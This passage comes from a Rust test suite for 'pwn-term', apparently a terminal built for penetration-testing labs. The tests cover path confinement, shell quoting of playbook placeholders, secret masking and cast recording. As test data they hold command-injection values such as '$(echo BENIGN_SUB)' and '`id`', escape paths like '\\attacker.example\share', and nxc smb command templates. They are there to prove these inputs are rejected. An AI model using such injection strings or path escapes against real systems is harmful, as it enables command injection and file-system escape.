        .map(|(col, (b, _))| (b, col))
        .collect();
    let map_b: Vec<(usize, usize)> = shifted_text
        .char_indices()
        .enumerate()
        .map(|(col, (b, _))| (b, col + 5))
        .collect();
    let sa = hl.scan_row(shifted_text, &map_a, &palette);
    let sb = hl.scan_row(shifted_text, &map_b, &palette);
    assert_eq!(sa[0].col_start, 0);
    assert_eq!(sb[0].col_start, 5);
}

#[test]
fn hardening_wsl_paths_playbooks_casttext_overflow_and_divider_clipping() {
    // 1. WSL `posix_to_host` must block Windows drive injection and `..` escape.
    let wsl_paths = BrokerPaths {
        opt: PathBuf::from(r"\\wsl.localhost\kali-linux\opt\pwn-broker"),
        home: PathBuf::from(r"\\wsl.localhost\kali-linux\home\kali\pwn-broker"),
        wsl_distro: Some("kali-linux".into()),
        opt_posix: "/opt/pwn-broker".into(),
        home_posix: "/home/kali/pwn-broker".into(),
    };
    let drive_attempt = wsl_paths.posix_to_host(r"/tmp/C:\Windows\System32");
    assert!(drive_attempt.starts_with(r"\\wsl.localhost\kali-linux"));
    let dotdot_attempt = wsl_paths.posix_to_host("/../../Windows/System32");
    assert!(dotdot_attempt.starts_with(r"\\wsl.localhost\kali-linux"));
    assert!(!dotdot_attempt.to_string_lossy().contains(".."));

    // 2. Single-pass `fill_placeholders` never re-substitutes placeholder text inside values.
    let mut vars = std::collections::BTreeMap::new();
    vars.insert("<Pass>".into(), "pa'ss<TargetIP>".into());
    vars.insert("<TargetIP>".into(), "10.10.10.161".into());
    let (filled, _) = fill_placeholders("nxc smb <TargetIP> -p '<Pass>'", &vars);
    assert_eq!(filled, "nxc smb 10.10.10.161 -p 'pa'\\''ss<TargetIP>'");

    // 3. `serve::sanitize_serve_address` neutralizes shell metacharacters.
    assert_eq!(
        pwn_term::broker::serve::sanitize_serve_address("10.10.14.23;echo hi"),
        "127.0.0.1"
    );
    assert_eq!(
        pwn_term::broker::serve::sanitize_serve_address("10.10.14.23"),
        "10.10.14.23"
    );

    // 4. `IpcEndpoint::parse` rejects non-loopback TCP endpoints.
    assert!(pwn_term::broker::ipc::IpcEndpoint::parse("tcp://192.168.1.5:47391").is_none());
    assert!(pwn_term::broker::ipc::IpcEndpoint::parse("tcp://127.0.0.1:47391").is_some());

    // 5. `casttext` handles extreme timestamps (1e308) and alt-screen shrink without panicking.
    let tmp = TempDir::new().unwrap();
    let cast = tmp.path().join("extreme.cast");
    fs::write(
        &cast,
        concat!(
            "{\"version\":3,\"term\":{\"cols\":40,\"rows\":10},\"timestamp\":1776400000,\"title\":\"forest dc01 box-1\"}\n",
            "[1e308,\"o\",\"hello\\r\\n\"]\n",
            "[0.1,\"o\",\"\\u001b[?1049hALT\"]\n",
            "[0.1,\"r\",\"20x4\"]\n",
            "[0.1,\"o\",\"\\u001b[?1049ldone\\r\\n\"]\n",
        ),
    )
    .unwrap();
    let rendered = render_text_copy(&cast, "forest", "box-1", "dc01").unwrap();
    assert!(rendered.contains("hello"));
    assert!(rendered.contains("done"));
    assert_eq!(
        pwn_term::record::casttext::infer_cast_metadata(&cast),
        Some(("forest".into(), "dc01".into(), "box-1".into()))
    );

    // 6. Strict pane clipping: an over-wide pane with highlight background must never bleed onto the 1px divider.
    let w = 800u32;
    let h = 400u32;
    let palette = ThemeKind::CycloramaDawn.palette();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(14.0, 1.25);
    let snap = pwn_term::broker::model::BrokerSnapshot::default();
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), None);
    let modal = CommandPalette::default();
    let left = Pane::new_headless(
        1,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        None,
        90, // intentionally wider than half-width rect (~39 cells)
        20,
        b"STATUS_LOGON_FAILURE STATUS_LOGON_FAILURE STATUS_LOGON_FAILURE STATUS_LOGON_FAILURE\r\n",
    );
    let right = Pane::new_headless(
        2,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        None,
        30,
        20,
        b"right\r\n",
    );
    let mut tab = Tab::new(1, 1);
    tab.root.split_pane(1, SplitDir::Horizontal, 2);
    let mut panes = HashMap::new();
    panes.insert(1, left);
    panes.insert(2, right);
    let mut buf = vec![0u32; (w * h) as usize];
    let hit = render_frame(
        &mut buf,
        w,
        h,
        &palette,
        &mut fonts,
        metrics,
        &[tab],
        0,
        &panes,
        &snap,
        &mut hl,
        &modal,
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    let div_x = hit.panes[0].outer.x + hit.panes[0].outer.w;
    let div_y = hit.panes[0].grid_rect.y + 4;
    let px = buf[(div_y * w + div_x) as usize];
    assert_eq!(
        px,
        palette.border.to_u32(),
        "left pane bled onto split divider pixel at x={div_x}, y={div_y}"
    );
}

#[test]
fn cli_binary_exit_codes_secret_masking_and_cast_text_safety() {
    let bin = env!("CARGO_BIN_EXE_pwn-term");

    // 1. `--version` exits 0 and prints version string.
    let ver = std::process::Command::new(bin)
        .arg("--version")
        .output()
        .unwrap();
    assert_eq!(ver.status.code(), Some(0));
    assert!(String::from_utf8_lossy(&ver.stdout).contains("pwn-term v"));

    // 2. Invalid CLI flag exits 2.
    let bad = std::process::Command::new(bin)
        .arg("--not-a-valid-flag")
        .output()
        .unwrap();
    assert_eq!(bad.status.code(), Some(2));

    // 3. `status --json` and `playbooks <name>` mask secrets by default; `--include-secrets` reveals.
    let (_tmp, paths) = build_fixture();
    let st = std::process::Command::new(bin)
        .env("NO_COLOR", "1")
        .args([
            "--broker-opt",
            paths.opt.to_str().unwrap(),
            "--broker-home",
            paths.home.to_str().unwrap(),
            "status",
            "--json",
        ])
        .output()
        .unwrap();
    assert_eq!(st.status.code(), Some(0));
    let st_out = String::from_utf8_lossy(&st.stdout);
    assert!(!st_out.contains("s3rvice"));
    assert!(!st_out.contains("31d6cfe0d16ae931b73c59d7e0c089c0"));

    let pb_masked = std::process::Command::new(bin)
        .env("NO_COLOR", "1")
        .args([
            "--broker-opt",
            paths.opt.to_str().unwrap(),
            "--broker-home",
            paths.home.to_str().unwrap(),
            "playbooks",
            "02-enum/smb",
        ])
        .output()
        .unwrap();
    assert_eq!(pb_masked.status.code(), Some(0));
    assert!(!String::from_utf8_lossy(&pb_masked.stdout).contains("s3rvice"));

    let pb_rev = std::process::Command::new(bin)
        .env("NO_COLOR", "1")
        .args([
            "--broker-opt",
            paths.opt.to_str().unwrap(),
            "--broker-home",
            paths.home.to_str().unwrap(),
            "playbooks",
            "02-enum/smb",
            "--include-secrets",
        ])
        .output()
        .unwrap();
    assert_eq!(pb_rev.status.code(), Some(0));
    assert!(String::from_utf8_lossy(&pb_rev.stdout).contains("s3rvice"));

    // 4. `cast-text` infers box/target from header and refuses overwrite without `--force`.
    let cast_tmp = TempDir::new().unwrap();
    let cast_path = cast_tmp.path().join("demo.cast");
    let mut w =
        CastWriter::create(cast_path.clone(), 80, 24, "forest dc01 box-1", Local::now()).unwrap();
    w.write_output(b"hello world\r\n").unwrap();
    w.finish().unwrap();

    let ct1 = std::process::Command::new(bin)
        .args(["cast-text", cast_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(ct1.status.code(), Some(0));
    let txt_content = fs::read_to_string(cast_path.with_extension("txt")).unwrap();
    assert!(txt_content.contains("box      forest  box-1"));
    assert!(txt_content.contains("target   dc01"));

    // Second run without `--force` refuses overwrite (exit 1).
    let ct2 = std::process::Command::new(bin)
        .args(["cast-text", cast_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(ct2.status.code(), Some(1));

    // Third run with `--force` succeeds (exit 0).
    let ct3 = std::process::Command::new(bin)
        .args(["cast-text", "--force", cast_path.to_str().unwrap()])
        .output()
        .unwrap();
    assert_eq!(ct3.status.code(), Some(0));
}

#[test]
fn edge_cases_scroll_wsl_confinement_quoting_masking_and_transcript_safety() {
    use pwn_term::broker::serve;
    use pwn_term::config::Osc52Policy;
    use pwn_term::ui::osc52_allowed;
    use std::collections::BTreeMap;

    // 1. Top-anchored partial scroll region (`ESC[1;3r` + `ESC[3S`) must not underflow/panic.
    let tmp = TempDir::new().unwrap();
    let cast = tmp.path().join("region.cast");
    let mut w = CastWriter::create(cast.clone(), 40, 6, "forest dc01 box-1", Local::now()).unwrap();
    w.write_output(b"first\r\nsecond\r\n\x1b[1;3r\x1b[3Sthird\r\n")
        .unwrap();
    w.finish().unwrap();
    let body = render_text_copy(&cast, "forest", "box-1", "dc01").unwrap();
    assert!(body.contains("third"));

    // 2. WSL `try_posix_to_host` / `posix_to_host` must reject non-`/` Windows drive & UNC paths.
    let wsl_paths = BrokerPaths {
        opt: PathBuf::from(r"\\wsl.localhost\kali-linux\opt\pwn-broker"),
        home: PathBuf::from(r"\\wsl.localhost\kali-linux\home\kali\pwn-broker"),
        wsl_distro: Some("kali-linux".into()),
        opt_posix: "/opt/pwn-broker".into(),
        home_posix: "/home/kali/pwn-broker".into(),
    };
    assert!(wsl_paths
        .try_posix_to_host(r"C:\Windows\System32")
        .is_none());
    assert!(wsl_paths
        .try_posix_to_host(r"\\attacker.example\share")
        .is_none());
    assert!(wsl_paths.try_posix_to_host("/tmp/a:b").is_none());
    assert!(wsl_paths
        .posix_to_host(r"C:\Windows\System32")
        .starts_with(r"\\wsl.localhost\kali-linux"));
    assert!(wsl_paths
        .posix_to_host(r"\\attacker.example\share")
        .starts_with(r"\\wsl.localhost\kali-linux"));

    // 3. `fill_placeholders` tracks unquoted `\'`, never leaks substituted `<Tag>` into `remaining`,
    //    and single-pass `PlaceholderPrompt` preserves literal `<Label>` inside `<Pass>` and quotes `O'Brien` + `<Share>`.
    let vars_bs = BTreeMap::from([("<Pass>".to_string(), "a';echo BENIGN;'".to_string())]);
    let (bs_filled, bs_rem) = fill_placeholders(r"echo it\'s '<Pass>'", &vars_bs);
    assert!(bs_rem.is_empty());
    assert_eq!(bs_filled, r"echo it\'s 'a'\'';echo BENIGN;'\'''");

    // Backslash before `<Placeholder>` inside double quotes (e.g. `"<Domain>\<User>"`) must NOT
    // swallow `<` AND must double the lone template `\` so values starting with `$`, `` ` ``,
    // `"`, or `\` cannot pair with it into `\\` and escape double quotes.
    let vars_dom = BTreeMap::from([
        ("<Domain>".to_string(), "corp".to_string()),
        ("<User>".to_string(), "alice".to_string()),
    ]);
    let (dom_filled, dom_rem) = fill_placeholders(r#""<Domain>\<User>""#, &vars_dom);
    assert!(dom_rem.is_empty(), "unexpected unfilled: {dom_rem:?}");
    assert_eq!(dom_filled, r#""corp\\alice""#);

    for (user_val, expected_cmd) in [
        ("$LABEL", r#""corp\\\$LABEL""#),
        ("$(echo BENIGN_SUB)", r#""corp\\\$(echo BENIGN_SUB)""#),
        (
            r#"" ; echo BENIGN_BREAK ; #"#,
            r#""corp\\\" ; echo BENIGN_BREAK ; #""#,
        ),
        ("`id`", r#""corp\\\`id\`""#),
        (r"\admin", r#""corp\\\\admin""#),
    ] {
        let vars_dq = BTreeMap::from([
            ("<Domain>".to_string(), "corp".to_string()),
            ("<User>".to_string(), user_val.to_string()),
        ]);
        let (dq_filled, dq_rem) = fill_placeholders(r#""<Domain>\<User>""#, &vars_dq);
        assert!(
            dq_rem.is_empty(),
            "unexpected unfilled for {user_val}: {dq_rem:?}"
        );
        assert_eq!(
            dq_filled, expected_cmd,
            "bad double-quote escape for {user_val}"
        );

        // Already-doubled `\\` in the template must not get tripled.
        let (dq2_filled, dq2_rem) = fill_placeholders(r#""<Domain>\\<User>""#, &vars_dq);
        assert!(dq2_rem.is_empty());
        assert_eq!(
            dq2_filled, expected_cmd,
            "bad doubled-backslash escape for {user_val}"
        );
    }

    // `validate_playbook_root` must reject empty, root, normalized-to-root, relative, and host paths.
    let wsl_pb_paths = BrokerPaths {
        opt: tmp.path().join("bad_pb_opt"),
        home: tmp.path().join("bad_pb_home"),
        wsl_distro: Some("kali-linux".into()),
        opt_posix: "/opt/pwn-broker".into(),
        home_posix: "/home/kali/pwn-broker".into(),
    };
    for bad in [
        "",
        "   ",
        "/",
        "/.",
        "//",
        "/..",
        "/a/..",
        "relative/dir",
        r"C:\Windows",
        r"\\attacker.example\share",
    ] {
        assert!(
            pwn_term::broker::playbooks::validate_playbook_root(&wsl_pb_paths, bad).is_none(),
            "expected playbook root rejection for {bad:?}"
        );
    }
    let valid_pb = pwn_term::broker::playbooks::validate_playbook_root(
        &wsl_pb_paths,
        "/opt/pwn-playbooks/notes",
    )
    .expect("valid POSIX playbook path must resolve");
    assert_eq!(
        valid_pb,
        PathBuf::from(r"\\wsl.localhost\kali-linux")
            .join("opt")
            .join("pwn-playbooks")
            .join("notes")
    );

    // `load_playbooks` must ignore empty, bare `/`, and non-`/` notes entries under WSL bridging.
    let bad_pb_opt = tmp.path().join("bad_pb_opt");
    fs::create_dir_all(bad_pb_opt.join("run")).unwrap();
    fs::create_dir_all(bad_pb_opt.join("tools")).unwrap();
    fs::write(
        bad_pb_opt.join("run").join("notes"),
        "/\nrelative/dir\nC:\\Windows\n",
    )
    .unwrap();
    fs::write(
        bad_pb_opt.join("tools").join("installed.toml"),
        "[[tool]]\nname = \"empty\"\nnotes = \"\"\n",
    )
    .unwrap();
    let bad_pb_paths = BrokerPaths {
        opt: bad_pb_opt,
        home: tmp.path().join("bad_pb_home"),
        wsl_distro: Some("nonexistent-distro-test".into()),
        opt_posix: "/opt/pwn-broker".into(),
        home_posix: "/home/kali/pwn-broker".into(),
    };
    assert!(pwn_term::broker::playbooks::load_playbooks(&bad_pb_paths).is_empty());

    // Deferred-EOF mode: child exit flushes `.cast` and stashes `TranscriptJob` without synchronous `.txt` render.
    let def_dir = tmp.path().join("rec_deferred");
    fs::create_dir_all(&def_dir).unwrap();
    let def_cfg = RecordConfig {
        auto_render_text: true,
        write_broker_marker: false,
        fallback_dir: Some(def_dir),
    };
    #[cfg(target_os = "windows")]
    let def_argv = vec![
        "cmd.exe".to_string(),
        "/C".to_string(),
        "echo deferred_ok".to_string(),
    ];
    #[cfg(not(target_os = "windows"))]
    let def_argv = vec![
        "/bin/sh".to_string(),
        "-c".to_string(),
        "echo deferred_ok".to_string(),
    ];
    let def_pane = Pane::spawn(
        101,
        SessionBackend::Exec {
            argv: def_argv,
            cwd: None,
        },
        Some("dc01".into()),
        None,
        80,
        24,
        1000,
        true,
        std::sync::Arc::new(|| {}),
        std::sync::Arc::new(|_, _| {}),
    )
    .unwrap();
    let def_paths = BrokerPaths {
        opt: tmp.path().join("opt"),
        home: tmp.path().join("home"),
        wsl_distro: None,
        opt_posix: String::new(),
        home_posix: String::new(),
    };
    let (_, def_cast) = def_pane
        .start_recording(
            &pwn_term::broker::model::BrokerSnapshot::default(),
            &def_paths,
            &def_cfg,
            None,
        )
        .unwrap();
    let deadline = std::time::Instant::now() + std::time::Duration::from_secs(5);
    while def_pane.is_alive() && std::time::Instant::now() < deadline {
        std::thread::sleep(std::time::Duration::from_millis(20));
    }
    assert!(!def_pane.is_alive());
    // `.txt` must not have been written synchronously on the PTY reader thread.
    assert!(!def_cast.with_extension("txt").exists());
    let (done_def, maybe_job) = def_pane.shutdown_and_stop_recording_deferred().unwrap();
    assert_eq!(done_def.cast_path, def_cast);
    let txt_out = maybe_job
        .expect("expected deferred TranscriptJob")
        .run()
        .unwrap();
    assert!(txt_out.is_file());

    let vars_tag = BTreeMap::from([("<Pass>".to_string(), "My<SecretTag>123".to_string())]);
    let (tag_filled, tag_rem) = fill_placeholders("nxc smb 10.10.10.161 -p '<Pass>'", &vars_tag);
    assert!(
        tag_rem.is_empty(),
        "must not leak secret tag into remaining: {tag_rem:?}"
    );
    assert_eq!(tag_filled, "nxc smb 10.10.10.161 -p 'My<SecretTag>123'");

    let real_vars = BTreeMap::from([
        ("<User>".to_string(), "O'Brien".to_string()),
        ("<Pass>".to_string(), "demo<Label>".to_string()),
    ]);
    let display_vars = BTreeMap::from([
        ("<User>".to_string(), "O'Brien".to_string()),
        ("<Pass>".to_string(), "••••••••".to_string()),
    ]);
    let raw_tpl = "cmd '<User>' '<Pass>' '<Label>'";
    let (_, pending) = fill_placeholders(raw_tpl, &real_vars);
    assert_eq!(pending, vec!["<Label>".to_string()]);
    let mut prompt = PlaceholderPrompt {
        raw_template: raw_tpl.into(),
        real_vars,
        display_vars,
        pending,
        index: 0,
        values: BTreeMap::new(),
        current_input: "x';echo BENIGN;'".into(),
    };
    let preview = prompt.preview();
    assert!(!preview.contains("demo<Label>"));
    assert!(preview.contains("••••••••"));
    let committed = prompt.commit_current().unwrap();
    assert_eq!(
        committed,
        "cmd 'O'\\''Brien' 'demo<Label>' 'x'\\'';echo BENIGN;'\\'''"
    );

    // 4. Percent-encoded serve tokens (e.g. `+` -> `%2B`) must be masked across all Serve palette rows.
    let offer_dir = tmp.path().join("offer");
    let tools_dir = tmp.path().join("tools");
    fs::create_dir_all(&offer_dir).unwrap();
    fs::create_dir_all(&tools_dir).unwrap();
    fs::write(offer_dir.join("readme.txt"), "text").unwrap();
    let token = "demo+item=1";
    let status = ServeStatus {
        pid: 1,
        box_id: "1".into(),
        box_name: "forest".into(),
        target: "dc01".into(),
        folder_posix: "/tmp/offer".into(),
        secret: token.into(),
        address: "127.0.0.1".into(),
        port: 8000,
        base_url: serve::base_url("127.0.0.1", 8000),
        upload_url_template: format!(
            "{}<filename>",
            serve::upload_base_url("127.0.0.1", 8000, token)
        ),
        offered: serve::offered_files(&offer_dir, &tools_dir, "127.0.0.1", 8000, token),
    };
    let srv_snap = pwn_term::broker::model::BrokerSnapshot {
        serve: Some(status),
        ..Default::default()
    };
    let mut pal = CommandPalette::default();
    pal.open_with(PaletteCategory::Serve, &srv_snap, None, false, true, 4444);
    assert_eq!(pal.items.len(), 4);
    for item in &pal.items {
        assert!(
            !item.preview.contains("demo%2Bitem"),
            "leaked encoded token: {}",
            item.preview
        );
        assert!(
            !item.subtitle.contains("demo%2Bitem"),
            "leaked encoded token: {}",
            item.subtitle
        );
        assert!(!item.preview.contains(token));
        assert!(!item.subtitle.contains(token));
    }

    // 5. Late-appearing sibling `.txt` must not be overwritten on automatic recording stop.
    let rec_dir = tmp.path().join("rec_noclobber");
    fs::create_dir_all(&rec_dir).unwrap();
    let rec_paths = BrokerPaths {
        opt: tmp.path().join("opt"),
        home: tmp.path().join("home"),
        wsl_distro: None,
        opt_posix: String::new(),
        home_posix: String::new(),
    };
    let rec_cfg = RecordConfig {
        auto_render_text: true,
        write_broker_marker: false,
        fallback_dir: Some(rec_dir),
    };
    let tap = RecorderTap::new();
    let (_, cast_file) = tap
        .start(
            2,
            None,
            40,
            6,
            None,
            &pwn_term::broker::model::BrokerSnapshot::default(),
            &rec_paths,
            &rec_cfg,
            None,
        )
        .unwrap();
    let txt_file = cast_file.with_extension("txt");
    fs::write(&txt_file, "separate document").unwrap();
    tap.on_output(b"test\r\n");
    let done = tap.stop().unwrap();
    assert_eq!(fs::read_to_string(&txt_file).unwrap(), "separate document");
    assert!(done.text_path.is_none());
    assert!(done.warning.is_some());

    // 6. OSC 52 policy gate: Disabled always blocks; FocusedOnly requires focused window + focused pane + <=64 KiB.
    assert!(!osc52_allowed(Osc52Policy::Disabled, true, Some(1), 1, 16));
    assert!(!osc52_allowed(
        Osc52Policy::FocusedOnly,
        false,
        Some(1),
        1,
        16
    ));
    assert!(!osc52_allowed(
        Osc52Policy::FocusedOnly,
        true,
        Some(2),
        1,
        16
    ));
    assert!(!osc52_allowed(
        Osc52Policy::FocusedOnly,
        true,
        Some(1),
        1,
        65_537
    ));
    assert!(osc52_allowed(
        Osc52Policy::FocusedOnly,
        true,
        Some(1),
        1,
        65_536
    ));

    // 7. Recording confinement refuses a `targets` junction/symlink escaping the box root.
    #[cfg(target_os = "windows")]
    {
        let box_dir = tmp.path().join("jbox");
        let outside_dir = tmp.path().join("outside_storage");
        fs::create_dir_all(&box_dir).unwrap();
        fs::create_dir_all(&outside_dir).unwrap();
        let junction = box_dir.join("targets");
        let mk = std::process::Command::new("cmd")
            .args([
                "/C",
                "mklink",
                "/J",
                junction.to_str().unwrap(),
                outside_dir.to_str().unwrap(),
            ])
            .output()
            .unwrap();
        if mk.status.success() {
            let mut b: pwn_term::broker::model::BoxInfo = serde_json::from_str(
                r#"{"id":"1","name":"jbox","platform":"testing","os":"","difficulty":"","status":"active","started":null,"finished":null,"last_target":null,"flags":{},"tools":[],"hosts":[],"folder_host":"","folder_posix":"/tmp/jbox"}"#,
            )
            .unwrap();
            b.folder_host = box_dir.clone();
            let snap = pwn_term::broker::model::BrokerSnapshot {
                active_box: Some(b),
                ..Default::default()
            };
            let cfg = RecordConfig {
                auto_render_text: false,
                write_broker_marker: false,
                fallback_dir: None,
            };
            let jtap = RecorderTap::new();
            let res = jtap.start(1, Some("one"), 40, 6, None, &snap, &rec_paths, &cfg, None);
            let _ = fs::remove_dir(&junction);
            assert!(
                res.is_err(),
                "recording through a box/targets junction escaping box root must fail"
            );
            assert!(!outside_dir.join("one").exists());
        }
    }
}

#[test]
fn ui_responsive_tabs_inverse_contrast_secret_masking_and_day_cli() {
    use pwn_term::broker::model::BrokerSnapshot;
    use pwn_term::cli::{ColorLevel, Console};
    use pwn_term::config::HighlightConfig;
    use pwn_term::highlight::SemanticHighlighter;
    use pwn_term::terminal::layout::{SplitDir, Tab};
    use pwn_term::terminal::Pane;
    use pwn_term::theme::Palette;
    use pwn_term::ui::font::FontAtlas;
    use pwn_term::ui::palette::{is_secret_placeholder, CommandPalette, PlaceholderPrompt};
    use pwn_term::ui::renderer::{
        render_frame, SearchState, HORIZON_RULE_H, PANE_HEADER_H, TAB_BAR_H,
    };
    use std::collections::{BTreeMap, HashMap};

    // 1. Day CLI Truecolor inks must switch to dark-on-light calibrated RGBs (not dark-mode pastel inks).
    let day_console = Console::with_levels(ColorLevel::Truecolor, ColorLevel::Truecolor, true);
    let ok_line = day_console.fmt_ok("ready");
    let warn_line = day_console.fmt_warn("caution");
    let fail_line = day_console.fmt_fail("error");
    let info_line = day_console.fmt_info("note");
    let prompt_line = day_console.fmt_prompt("pwn-term status");
    assert!(
        ok_line.contains("38;2;18;114;71m"),
        "expected Day ok ink, got {ok_line:?}"
    );
    assert!(
        warn_line.contains("38;2;136;88;0m"),
        "expected Day warn ink, got {warn_line:?}"
    );
    assert!(
        fail_line.contains("38;2;185;28;46m"),
        "expected Day fail ink, got {fail_line:?}"
    );
    assert!(
        info_line.contains("38;2;22;70;105m"),
        "expected Day info ink, got {info_line:?}"
    );
    assert!(
        prompt_line.contains("38;2;173;61;10m"),
        "expected Day accent ink, got {prompt_line:?}"
    );

    // 2. CLI binary: branded clap error (exit 2), recovery hint on missing playbook, and parseable `config` stdout.
    let exe = env!("CARGO_BIN_EXE_pwn-term");
    let bad_arg = std::process::Command::new(exe)
        .arg("--nonexistent-flag-xyz")
        .env("NO_COLOR", "1")
        .output()
        .unwrap();
    assert_eq!(bad_arg.status.code(), Some(2));
    let bad_err = String::from_utf8_lossy(&bad_arg.stderr);
    assert!(
        bad_err.contains("[x]"),
        "expected branded [x] error: {bad_err}"
    );
    assert!(
        bad_err.contains("pwn-term --help"),
        "expected recovery hint: {bad_err}"
    );

    // Missing required argument preserves `<CAST>` detail in branded `[x]` error (no truncated dangling colon).
    let missing_cast = std::process::Command::new(exe)
        .arg("cast-text")
        .env("NO_COLOR", "1")
        .output()
        .unwrap();
    assert_eq!(missing_cast.status.code(), Some(2));
    let missing_err = String::from_utf8_lossy(&missing_cast.stderr);
    assert!(
        missing_err.contains("[x]"),
        "expected branded [x]: {missing_err}"
    );
    assert!(
        missing_err.contains("<CAST>"),
        "missing arg detail dropped: {missing_err}"
    );

    // `--help` wraps cleanly at <= 94 columns thanks to clap `wrap_help` + `term_width(92)`.
    let help_out = std::process::Command::new(exe)
        .arg("--help")
        .env("NO_COLOR", "1")
        .output()
        .unwrap();
    assert!(help_out.status.success());
    let help_str = String::from_utf8_lossy(&help_out.stdout);
    let max_help_col = help_str
        .lines()
        .map(|l| l.chars().count())
        .max()
        .unwrap_or(0);
    assert!(
        max_help_col <= 94,
        "expected wrapped help <= 94 cols, got {max_help_col}:\n{help_str}"
    );

    let cfg_out = std::process::Command::new(exe)
        .arg("config")
        .env("NO_COLOR", "1")
        .output()
        .unwrap();
    assert!(cfg_out.status.success());
    let cfg_stdout = String::from_utf8_lossy(&cfg_out.stdout);
    assert!(
        cfg_stdout.starts_with("# config path:"),
        "config path line must be a TOML comment so stdout parses: {cfg_stdout}"
    );
    let parsed_cfg: pwn_term::config::Config =
        toml::from_str(&cfg_stdout).expect("pwn-term config stdout must parse cleanly as TOML");
    assert!(!parsed_cfg.theme.label().is_empty());

    // 3. Manual secret placeholder masking in PlaceholderPrompt (input + live preview) with intact commit.
    assert!(is_secret_placeholder("<Pass>"));
    assert!(is_secret_placeholder("<NTLMHash>"));
    assert!(is_secret_placeholder("<Token>"));
    assert!(!is_secret_placeholder("<Share>"));
    let mut prompt = PlaceholderPrompt {
        raw_template: "nxc smb 10.10.10.161 -u '<User>' -p '<Pass>' -s '<Share>'".into(),
        real_vars: BTreeMap::from([("<User>".into(), "svc".into())]),
        display_vars: BTreeMap::from([("<User>".into(), "svc".into())]),
        pending: vec!["<Pass>".into(), "<Share>".into()],
        index: 0,
        values: BTreeMap::new(),
        current_input: "S3cretP@ss".into(),
    };
    assert!(prompt.is_current_secret());
    assert_eq!(prompt.display_input(false), "••••••••••");
    assert_eq!(prompt.display_input(true), "S3cretP@ss");
    let masked_pv = prompt.preview_with_reveal(false);
    assert!(
        !masked_pv.contains("S3cretP@ss"),
        "typed secret leaked into preview: {masked_pv}"
    );
    assert!(masked_pv.contains("••••••••"));
    assert!(prompt.preview_with_reveal(true).contains("S3cretP@ss"));
    assert!(prompt.commit_current().is_none()); // advances to <Share>
    assert!(!prompt.is_current_secret());
    prompt.current_input = "SYSVOL".into();
    let masked_after = prompt.preview_with_reveal(false);
    assert!(
        !masked_after.contains("S3cretP@ss"),
        "previously entered secret leaked: {masked_after}"
    );
    assert!(masked_after.contains("SYSVOL"));
    let final_cmd = prompt.commit_current().expect("final command");
    assert!(final_cmd.contains("'S3cretP@ss'"));
    assert!(final_cmd.contains("'SYSVOL'"));

    // 3b. Opening a playbook while `reveal_secrets = true` must still keep masked `display_vars`
    // inside `InsertPlaybookCommand` so toggling `Tab` inside `PlaceholderPrompt` never leaks `<Pass>`.
    let mut revealed_snap = BrokerSnapshot::default();
    revealed_snap.creds.push(pwn_term::broker::model::CredInfo {
        n: 1,
        username: "svc".into(),
        domain: "htb.local".into(),
        secret: "AutofillSecret99".into(),
        kind: "password".into(),
        found_on: "dc01".into(),
        works_on: vec![],
        note: String::new(),
    });
    std::sync::Arc::make_mut(&mut revealed_snap.playbooks).push(
        pwn_term::broker::model::PlaybookEntry {
            name: "demo".into(),
            rel: "demo.md".into(),
            title: "Demo".into(),
            package: "test".into(),
            file_host: PathBuf::from("demo.md"),
            placeholders: vec!["<Pass>".into(), "<Token>".into()],
            body_lines: vec![],
            commands: vec![pwn_term::broker::model::PlaybookCommand {
                section: "Auth".into(),
                command: "tool -p '<Pass>' -t '<Token>'".into(),
            }],
        },
    );
    let mut rev_pal = CommandPalette {
        open: true,
        active_playbook: Some("demo.md".into()),
        reveal_secrets: true,
        ..Default::default()
    };
    rev_pal.rebuild(&revealed_snap, None, false, true, 4444);
    let item = rev_pal.items.first().expect("playbook command row");
    if let pwn_term::ui::palette::PaletteAction::InsertPlaybookCommand {
        raw_template,
        real_vars,
        display_vars,
        pending,
        ..
    } = &item.action
    {
        let p = PlaceholderPrompt {
            raw_template: raw_template.clone(),
            real_vars: real_vars.clone(),
            display_vars: display_vars.clone(),
            pending: pending.clone(),
            index: 0,
            values: BTreeMap::new(),
            current_input: "TypedTok77".into(),
        };
        let pv_masked = p.preview_with_reveal(false);
        assert!(
            !pv_masked.contains("AutofillSecret99"),
            "autofilled secret leaked after toggling masked: {pv_masked}"
        );
        assert!(
            !pv_masked.contains("TypedTok77"),
            "typed token leaked while masked: {pv_masked}"
        );
    } else {
        panic!("expected InsertPlaybookCommand");
    }
    // Toggling secrets off and rebuilding clears cached plaintext titles & previews on the playbook list.
    rev_pal.reveal_secrets = false;
    rev_pal.rebuild(&revealed_snap, None, false, true, 4444);
    for row in &rev_pal.items {
        assert!(
            !row.title.contains("AutofillSecret99"),
            "stale revealed title: {}",
            row.title
        );
        assert!(
            !row.preview.contains("AutofillSecret99"),
            "stale revealed preview: {}",
            row.preview
        );
    }

    // 4. Inverse-video cell must NOT receive incompatible semantic highlight fg/bg colors.
    let dawn = Palette::cyclorama_dawn();
    let mut fonts = FontAtlas::new(None);
    let metrics = fonts.cell_metrics(14.0, 1.25);
    let mut hl = SemanticHighlighter::new(HighlightConfig::default(), None);
    let inv_pane = Pane::new_headless(
        1,
        SessionBackend::Local {
            shell: None,
            cwd: None,
        },
        Some("dc01".into()),
        60,
        10,
        b"\x1b[7mWARN 10.10.10.161 DENIED\x1b[0m\r\n",
    );
    let mut panes = HashMap::new();
    panes.insert(1u64, inv_pane);
    let tabs = vec![Tab::new(1, 1)];
    let mut buf = vec![0u32; 800 * 300];
    let _ = render_frame(
        &mut buf,
        800,
        300,
        &dawn,
        &mut fonts,
        metrics,
        &tabs,
        0,
        &panes,
        &BrokerSnapshot::default(),
        &mut hl,
        &CommandPalette::default(),
        &SearchState::default(),
        None,
        true,
        8,
        1.0,
    );
    // Row 0 of the grid should contain inverted white background (`dawn.fg`) pixels and ZERO amber `warn_ink` pixels.
    let grid_y0 = (TAB_BAR_H + HORIZON_RULE_H + PANE_HEADER_H + 8) as usize;
    let mut saw_inv_bg = false;
    let mut saw_warn_ink = false;
    for y in grid_y0..(grid_y0 + metrics.cell_h as usize) {
        for x in 8..200 {
            let px = buf[y * 800 + x];
            if px == dawn.fg.to_u32() {
